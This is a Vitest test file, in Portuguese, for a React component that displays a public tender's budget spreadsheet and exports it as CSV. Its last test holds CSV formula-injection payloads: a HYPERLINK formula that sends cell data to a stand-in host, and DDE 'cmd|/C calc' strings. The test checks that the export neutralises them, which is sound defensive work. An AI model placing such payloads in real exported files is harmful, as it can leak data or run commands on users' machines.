// @vitest-environment jsdom
import {cleanup, fireEvent, screen} from '@testing-library/react';
import {afterEach, describe, expect, it, vi} from 'vitest';
import type {LinhaPlanilha, Planilha} from '../dados/tipos';
import {fonteFalsa, renderizar} from '../testes/apoio';
import {PlanilhaEdital, csvDaPlanilha, frenteAoEstimado, textoBdi} from './PlanilhaEdital';

afterEach(cleanup);

const ID = 'pncp~44239770000167-1-000172/2026';

const linha = (
  ordem: number,
  total: string,
  classe: LinhaPlanilha['classe'],
  acum: string | null,
  extra: Partial<LinhaPlanilha> = {},
): LinhaPlanilha => ({
  ordem,
  item: `1.${ordem}`,
  codigo_referencia: '90701',
  fonte_referencia: 'SINAPI',
  data_base: null,
  secao: null,
  descricao: ordem === 2 ? 'Tubo PVC; "DN 150"' : `Serviço ${ordem}`,
  unidade: 'm',
  quantidade: '10.00',
  preco_sem_bdi: null,
  preco_unitario: String(Number(total) / 10),
  preco_total: total,
  bdi: null,
  conferida: true,
  tipo: 'item',
  e_agrupadora: false,
  servico: null,
  pagina_documento: 1,
  percentual: acum === null ? null : '0',
  percentual_acumulado: acum,
  classe,
  ...extra,
});

const PLANILHA: Planilha = {
  status: 'extraida',
  documento: 'Planilha Orçamentária.pdf',
  metodo: 'deterministico',
  total_linhas: 4,
  linhas_fora_das_somas: 1,
  linhas_conta_exata: 3,
  linhas_com_servico: 1,
  total_planilha: '1000',
  total_declarado: '1000',
  soma_confere: true,
  bdi_nos_precos: 'sim',
  bdi_fora_das_linhas: null,
  bdi_citado: null,
  total_com_bdi: '1000',
  valor_estimado: '1000',
  razao_estimado: '1.0000',
  confere_estimado: true,
  abc: [
    {classe: 'A', linhas: 1, valor: '850', percentual: '0.8500'},
    {classe: 'B', linhas: 1, valor: '100', percentual: '0.1000'},
    {classe: 'C', linhas: 1, valor: '50', percentual: '0.0500'},
  ],
  bdis: [{bdi: '0.2484', linhas: 3}],
  pagina: 1,
  paginas: 1,
  por_pagina: 500,
  linhas: [
    linha(1, '850', 'A', '0.8500', {quantidade: '0.125'}),
    linha(2, '100', 'B', '0.9500'),
    linha(3, '50', 'C', '1.0000'),
    linha(4, '1000', null, null, {
      item: '1',
      descricao: 'Serviços preliminares',
      tipo: 'agrupadora',
      e_agrupadora: true,
    }),
  ],
};

const montar = (planilha: Planilha | null) =>
  renderizar(<PlanilhaEdital id={ID} />, {fonte: fonteFalsa({planilha: async () => planilha})});

describe('PlanilhaEdital', () => {
  it('mostra totais, ABC e as linhas; o filtro de classe corta a tabela', async () => {
    montar(PLANILHA);

    expect(await screen.findByText('Serviço 1')).toBeTruthy();
    expect(screen.getByText(/100% do estimado de R\$ 1 mil \(confere\)/)).toBeTruthy();
    expect(screen.getByText(/Soma dos itens confere com o total declarado/)).toBeTruthy();
    expect(screen.getByText(/Curva ABC: A: 1 item \(85%\)/)).toBeTruthy();
    expect(screen.getByText('BDI declarado 24,8% em 3 de 3 itens')).toBeTruthy();
    expect(screen.getByText(/1 linhas de etapa, BDI ou total fora das somas/)).toBeTruthy();
    expect(screen.getByText('85,0%')).toBeTruthy();
    // Quantidade com as casas que tem (0,125, não 0,13); a etapa vem marcada, sem classe.
    expect(screen.getByText('0,125')).toBeTruthy();
    expect(screen.getByText('etapa')).toBeTruthy();

    fireEvent.click(screen.getByRole('button', {name: 'C'}));
    expect(screen.queryByText('Serviço 1')).toBeNull();
    expect(screen.queryByText('Serviços preliminares')).toBeNull();
    expect(screen.getByText('Serviço 3')).toBeTruthy();
  });

  it('sem planilha lida diz que não há', async () => {
    montar({...PLANILHA, status: null, total_linhas: 0, linhas: []});
    expect(await screen.findByText('Sem planilha orçamentária lida para este edital.')).toBeTruthy();
  });

  it('planilha lida sem a tabela completa ainda diz isso', async () => {
    montar({...PLANILHA, total_linhas: 0, linhas: []});
    expect(
      await screen.findByText('Planilha lida; a tabela completa deste edital ainda não foi gerada.'),
    ).toBeTruthy();
  });

  it('exporta o CSV das linhas filtradas', async () => {
    const criar = vi.fn(() => 'blob:x');
    vi.stubGlobal('URL', {...URL, createObjectURL: criar, revokeObjectURL: vi.fn()});
    const clique = vi.spyOn(HTMLAnchorElement.prototype, 'click').mockImplementation(() => {});
    montar(PLANILHA);

    fireEvent.click(await screen.findByRole('button', {name: 'Exportar CSV'}));

    expect(criar).toHaveBeenCalledOnce();
    expect(clique).toHaveBeenCalledOnce();
    vi.unstubAllGlobals();
    clique.mockRestore();
  });
});

describe('texto da razão e do BDI', () => {
  it('acima do estimado aponta linha em dobro; abaixo, lote ou BDI fora', () => {
    expect(frenteAoEstimado({...PLANILHA, razao_estimado: '1.1800'})).toMatch(
      /acima do estimado, conferir linhas de subtotal, etapa ou BDI contadas em dobro/,
    );
    expect(
      frenteAoEstimado({...PLANILHA, razao_estimado: '0.8000', bdi_nos_precos: 'desconhecido'}),
    ).toMatch(/abaixo do estimado, pode ser só um lote ou parte, ou BDI fora das linhas/);
    expect(frenteAoEstimado({...PLANILHA, razao_estimado: '0.5000'})).toMatch(
      /só um lote ou parte da obra$/,
    );
    expect(frenteAoEstimado({...PLANILHA, razao_estimado: null})).toBe(
      'sem valor estimado para comparar',
    );
  });

  it('não afirma BDI sem evidência; com BDI no rodapé, mostra o total com ele', () => {
    const semBdi = {...PLANILHA, bdis: [], bdi_nos_precos: 'desconhecido' as const};
    expect(textoBdi(semBdi)).toBe('BDI não identificado nas linhas: os preços podem estar sem BDI');
    // N1: BDI citado sem o total declarado confirmar é só dica.
    expect(textoBdi({...semBdi, bdi_citado: '0.2500'})).toBe(
      'BDI não identificado nas linhas; o documento menciona BDI de 25,0%',
    );
    const fora = {
      ...semBdi,
      bdi_nos_precos: 'nao' as const,
      bdi_fora_das_linhas: '0.2500',
      total_planilha: '800',
      total_com_bdi: '1000',
    };
    expect(textoBdi(fora)).toBe(
      'BDI aplicado fora das linhas (25,0%): soma dos itens R$ 800,00, com BDI R$ 1 mil',
    );
  });
});

describe('csvDaPlanilha', () => {
  it('usa ; e vírgula decimal, com BOM, percentual e aspas quando precisa', () => {
    const csv = csvDaPlanilha(PLANILHA.linhas.slice(1, 2));
    const [cabecalho, primeira] = csv.slice(1).split('\r\n');

    expect(csv.charCodeAt(0)).toBe(0xfeff);
    expect(cabecalho).toBe(
      'Item;Código;Fonte;Data-base;Seção;Descrição;Unidade;Quantidade;Preço unitário sem BDI;' +
        'BDI (%);Preço unitário;Total;% acumulado;Classe ABC;Tipo',
    );
    expect(primeira).toBe('1.2;90701;SINAPI;;;"Tubo PVC; ""DN 150""";m;10,00;;;10;100;95,00;B;item');
  });

  it('neutraliza fórmula no começo de qualquer texto', () => {
    const perigosas = [
      linha(1, '50', 'A', '1', {descricao: '=HYPERLINK("http://x.y/?"&A1;"ver")'}),
      linha(2, '50', 'A', '1', {item: '+1', descricao: '@SUM(1+1)*cmd|\' /C calc\'!A0'}),
      linha(3, '50', 'A', '1', {descricao: "-2+3+cmd|'/C calc'!A0 TUBO PVC", unidade: '=1'}),
    ];
    const [, a, b, c] = csvDaPlanilha(perigosas).slice(1).split('\r\n');

    expect(a).toContain(`;"'=HYPERLINK(""http://x.y/?""&A1;""ver"")";`);
    expect(b.startsWith("'+1;")).toBe(true);
    expect(b).toContain(";'@SUM(1+1)*cmd|' /C calc'!A0;");
    expect(c).toContain(";'-2+3+cmd|'/C calc'!A0 TUBO PVC;'=1;");
  });
});
